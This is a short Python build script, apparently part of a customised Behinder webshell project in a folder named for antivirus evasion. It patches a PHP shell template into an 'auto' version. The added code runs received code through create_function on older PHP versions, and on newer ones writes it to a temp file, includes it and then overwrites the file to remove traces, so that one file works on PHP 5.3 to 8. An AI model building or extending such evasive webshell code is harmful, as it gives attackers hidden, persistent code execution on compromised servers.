# -*- coding: utf-8 -*-
"""生成自适应模板 php_univ_auto.php：基于单分支 univ8，加回 function_exists 分流。
   PHP ≤7.4 → create_function；PHP 8.x → 临时文件 include。一个文件通吃 5.3~8。"""
import os

SRC = r"D:/冰蝎二开/work/univ-build/freekill/php_univ8.php"
DST = r"D:/冰蝎二开/work/univ-build/freekill/php_univ_auto.php"

OLD = (
    "\t$tf=sys_get_temp_dir().DIRECTORY_SEPARATOR.'x'.substr(md5($kx8hb),0,8).'.tmp';\n"
    "\tfile_put_contents($tf,'<?php '.$cd4r);\n"
    "\tinclude $tf;\n"
    "\tfile_put_contents($tf,rb8(32));\n"
)
NEW = (
    "\tif(function_exists($fn9t)){\n"
    "\t\t$f=$fn9t('',$cd4r);\n"
    "\t\t$f();\n"
    "\t}else{\n"
    "\t\t$tf=sys_get_temp_dir().DIRECTORY_SEPARATOR.'x'.substr(md5($kx8hb),0,8).'.tmp';\n"
    "\t\tfile_put_contents($tf,'<?php '.$cd4r);\n"
    "\t\tinclude $tf;\n"
    "\t\tfile_put_contents($tf,rb8(32));\n"
    "\t}\n"
)

t = open(SRC, encoding="utf-8").read()
assert OLD in t, "exec block not found"
out = t.replace(OLD, NEW, 1)
open(DST, "w", encoding="utf-8", newline="\n").write(out)
print("WROTE", DST, len(out.encode("utf-8")), "bytes")
i = out.find("\tif(function_exists")
print(out[i:i + 330])
